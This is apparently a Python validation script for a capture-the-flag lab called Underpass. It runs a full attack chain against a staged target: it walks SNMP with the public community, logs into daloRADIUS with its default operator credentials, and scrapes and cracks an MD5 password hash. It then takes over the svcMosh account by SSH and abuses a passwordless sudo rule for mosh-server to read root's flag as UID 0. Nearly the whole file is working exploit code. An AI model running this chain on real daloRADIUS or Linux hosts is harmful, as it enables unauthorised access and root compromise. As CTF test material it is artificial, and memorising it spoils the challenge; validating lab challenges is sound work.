#!/usr/bin/env python3
"""Full network-only player path for each Underpass Challenge, from a clean target."""
from __future__ import annotations

import fcntl
import hashlib
import html
import json
import os
import pty
import re
import select
import signal
import socket
import struct
import subprocess
import termios
import time
from html.parser import HTMLParser
from http.cookiejar import CookieJar
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener

HOST = os.environ.get("TARGET_HOST", "underpass-target")
BASE_URL = os.environ.get("TARGET_URL", f"http://{HOST}").rstrip("/")
SCENARIO = os.environ.get("SCENARIO", "integrated")
MANIFEST = os.environ.get("FLAG_MANIFEST", "/opt/staged-tests/manifest.json")
WORDLIST = os.environ.get("WORDLIST", "/opt/staged-tests/underpass-ci-wordlist.txt")
OPERATOR_USER = "administrator"
OPERATOR_PASSWORD = "radius"
SSH_USER = "svcMosh"

if SCENARIO not in {"snmp", "mosh", "integrated"}:
    raise SystemExit(f"Unknown Underpass scenario: {SCENARIO}")


class CsrfToken(HTMLParser):
    def __init__(self):
        super().__init__()
        self.value = None

    def handle_starttag(self, tag, attrs):
        values = dict(attrs)
        if tag == "input" and values.get("name") == "csrf_token":
            self.value = values.get("value")


def load_flags():
    with open(MANIFEST, encoding="utf-8") as handle:
        manifest = json.load(handle)
    if manifest.get("version") != "0.1.0":
        raise AssertionError("Unexpected Underpass Flag release")
    flags = manifest.get("flags", {})
    if set(flags) != {"user", "root"}:
        raise AssertionError("Underpass manifest must contain User and Root Flags")
    return flags


def http_request(path, body=None, opener=None, timeout=12):
    client = opener or build_opener()
    headers = {}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    request = Request(BASE_URL + path, data=body, headers=headers)
    try:
        with client.open(request, timeout=timeout) as response:
            return response.status, response.geturl(), response.read()
    except HTTPError as error:
        return error.code, error.geturl(), error.read()


def check_snmp_discovery():
    command = [
        "snmpwalk", "-v2c", "-c", "public", "-On", "-t", "2", "-r", "1",
        HOST, "1.3.6.1.2.1.1",
    ]
    result = subprocess.run(command, capture_output=True, text=True, timeout=15)
    if result.returncode != 0:
        raise AssertionError(f"SNMPv2c system walk failed: {result.stderr[:500]}")
    lines = result.stdout.splitlines()
    if "daloRADIUS" not in result.stdout or "UnDerPass.internal" not in result.stdout:
        raise AssertionError(f"SNMP system walk did not expose the daloRADIUS sysName clue: {result.stdout[:1000]!r}")
    print("PASS: unauthenticated SNMPv2c system walk exposes the daloRADIUS service clue", flush=True)


def discover_operator_path():
    status, _, body = http_request("/")
    if status != 200 or b"Apache2 Ubuntu Default Page" not in body:
        raise AssertionError("Expected the real default Apache landing page")
    candidates = ("admin", "phpmyadmin", "radius", "daloradius", "server-status")
    discovered = None
    for candidate in candidates:
        code, _, _ = http_request(f"/{candidate}/")
        if candidate == "daloradius" and code in (200, 301, 302, 403):
            discovered = candidate
            print(f"PASS: HTTP candidate /{candidate}/ returned {code}; verify the native application endpoint next", flush=True)
            break
    if discovered != "daloradius":
        raise AssertionError("HTTP candidate enumeration did not discover the daloRADIUS directory")
    login_path = "/daloradius/app/operators/login.php"
    code, _, page = http_request(login_path)
    if code != 200 or b"daloRADIUS :: Login" not in page:
        raise AssertionError("The discovered native daloRADIUS Operator login page did not render")
    if b"2.2 beta" not in page:
        raise AssertionError("The expected upstream daloRADIUS version is not visible")
    print("PASS: Apache landing page -> HTTP directory candidate discovery -> native daloRADIUS 2.2 beta Operator page", flush=True)


def authenticate_operator():
    client = build_opener(HTTPCookieProcessor(CookieJar()))
    login_path = "/daloradius/app/operators/login.php"
    response = client.open(BASE_URL + login_path, timeout=12)
    login_html = response.read().decode("utf-8", "replace")
    parser = CsrfToken()
    parser.feed(login_html)
    if not parser.value:
        raise AssertionError("Native Operator login form did not expose its CSRF token")

    data = urlencode({
        "operator_user": OPERATOR_USER,
        "operator_pass": OPERATOR_PASSWORD,
        "csrf_token": parser.value,
        "location": "default",
    }).encode()
    request = Request(
        BASE_URL + "/daloradius/app/operators/dologin.php",
        data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    with client.open(request, timeout=12) as response:
        dashboard = response.read().decode("utf-8", "replace")
        final_url = response.geturl()
    if "home-main.php" not in final_url or "daloRADIUS :: Login" in dashboard:
        raise AssertionError("The upstream default Operator credentials were rejected")
    print("PASS: upstream default Operator credentials authenticate through the native CSRF-protected form", flush=True)
    return client


def extract_svcmosh_hash(client):
    with client.open(BASE_URL + "/daloradius/app/operators/mng-list-all.php", timeout=12) as response:
        page = response.read().decode("utf-8", "replace")
    if "svcMosh" not in page:
        raise AssertionError("The authenticated RADIUS account listing did not contain svcMosh")

    rows = re.findall(r"(?is)<tr\b[^>]*>.*?</tr>", page)
    candidates = []
    for row in rows:
        if "svcMosh" not in row:
            continue
        visible = html.unescape(re.sub(r"<[^>]+>", " ", row))
        candidates.extend(re.findall(r"\b[0-9a-fA-F]{32}\b", visible))
        candidates.extend(re.findall(r"\b[0-9a-fA-F]{32}\b", html.unescape(row)))
    candidates = list(dict.fromkeys(value.upper() for value in candidates))
    if not candidates:
        position = page.find("svcMosh")
        if position >= 0:
            context = page[max(0, position - 1600):position + 3200]
            candidates.extend(re.findall(r"\b[0-9a-fA-F]{32}\b", html.unescape(context)))
    candidates = list(dict.fromkeys(value.upper() for value in candidates))
    if len(candidates) != 1:
        raise AssertionError(f"Could not isolate the svcMosh MD5 hash from its real table row: {candidates!r}")
    print("PASS: native Operator user listing exposes the svcMosh MD5-Password record", flush=True)
    return candidates[0]


def crack_md5(hash_value):
    with open(WORDLIST, encoding="utf-8", errors="replace") as handle:
        words = [line.strip() for line in handle if line.strip()]
    for word in words:
        if hashlib.md5(word.encode("utf-8")).hexdigest().upper() == hash_value:
            print("PASS: offline raw-MD5 dictionary recovery matched the RADIUS hash", flush=True)
            return word
    raise AssertionError("The exposed svcMosh MD5 hash was not recoverable with the deterministic CI dictionary")


def ssh_run(password, command):
    args = [
        "sshpass", "-e", "ssh",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "ConnectTimeout=8",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        "-o", "LogLevel=ERROR",
        f"{SSH_USER}@{HOST}",
        command,
    ]
    env = dict(os.environ, SSHPASS=password)
    result = subprocess.run(
        args, capture_output=True, text=True, timeout=20, env=env, check=False
    )
    if result.returncode:
        raise RuntimeError(
            f"SSH command failed ({result.returncode}): {result.stderr[:500]}"
        )
    return result.stdout


def check_ssh_foothold(password):
    username = ssh_run(password, "id -un").strip()
    if username != SSH_USER:
        raise AssertionError(f"SSH authenticated as unexpected account: {username!r}")
    print("PASS: cracked RADIUS password authenticates to native OpenSSH as svcMosh", flush=True)


def check_user_flag(password, expected):
    value = ssh_run(password, "cat /home/svcMosh/user.txt").strip()
    if value != expected:
        raise AssertionError("User Flag read over SSH differs from the immutable release manifest")
    print("PASS: exact User Flag read from the real svcMosh home directory over SSH", flush=True)


def check_root_flag(password, expected):
    sudo_rules = ssh_run(password, "sudo -n -l")
    if "/usr/bin/mosh-server" not in sudo_rules or "NOPASSWD" not in sudo_rules:
        raise AssertionError(f"Expected native sudo Mosh rule missing: {sudo_rules[:600]!r}")

    result = ssh_run(password, "sudo -n /usr/bin/mosh-server new -p 60002")
    match = re.search(r"MOSH CONNECT\s+60002\s+(\S+)", result)
    if not match:
        raise AssertionError("Privileged mosh-server did not return genuine UDP connection parameters")

    master, slave = pty.openpty()
    fcntl.ioctl(slave, termios.TIOCSWINSZ, struct.pack("HHHH", 35, 125, 0, 0))
    env = dict(os.environ, MOSH_KEY=match.group(1), TERM="xterm", LANG="C.UTF-8")
    client = subprocess.Popen(
        ["mosh-client", socket.gethostbyname(HOST), "60002"],
        stdin=slave, stdout=slave, stderr=slave, env=env, start_new_session=True,
    )
    os.close(slave)
    received = bytearray()
    command = b'printf "TTPROOT_%s_%s\\n" "$(id -u)" "$(cat /root/root.txt)"\r'
    deadline = time.monotonic() + 35
    last_sent = 0.0
    try:
        while time.monotonic() < deadline:
            if client.poll() is not None:
                raise AssertionError(
                    f"mosh-client exited before terminal reply ({client.returncode}); "
                    f"terminal={bytes(received)[-1000:]!r}"
                )
            now = time.monotonic()
            if now - last_sent > 3.0:
                os.write(master, command)
                last_sent = now
            ready, _, _ = select.select([master], [], [], 0.6)
            if ready:
                try:
                    data = os.read(master, 32768)
                except OSError:
                    data = b""
                received.extend(data)
                if len(received) > 150000:
                    received = received[-100000:]
                visible = re.sub(rb"\x1b\[[0-9;?]*[ -/]*[@-~]", b"", bytes(received))
                found = re.search(rb"TTPROOT_([0-9]+)_(TTP\{[a-z2-7]{16}\})", visible)
                if found:
                    if found.group(1) != b"0":
                        raise AssertionError("Mosh terminal command did not execute as UID 0")
                    actual = found.group(2).decode("ascii")
                    if actual != expected:
                        raise AssertionError("Root Flag read over Mosh differs from the immutable release manifest")
                    print("PASS: sudo Mosh UDP session -> UID 0 -> exact Root Flag from /root/root.txt", flush=True)
                    return
        raise AssertionError("Mosh client received no matching root.txt response over UDP")
    finally:
        if client.poll() is None:
            client.send_signal(signal.SIGTERM)
        try:
            client.wait(timeout=3)
        except subprocess.TimeoutExpired:
            client.kill()
            client.wait(timeout=3)
        os.close(master)


def main():
    flags = load_flags()
    check_snmp_discovery()
    discover_operator_path()
    operator = authenticate_operator()
    hash_value = extract_svcmosh_hash(operator)
    password = crack_md5(hash_value)
    check_ssh_foothold(password)

    if SCENARIO in {"snmp", "integrated"}:
        check_user_flag(password, flags["user"])
    if SCENARIO in {"mosh", "integrated"}:
        check_root_flag(password, flags["root"])

    print(f"PASS: Underpass {SCENARIO} Challenge completed from a clean target", flush=True)


if __name__ == "__main__":
    main()
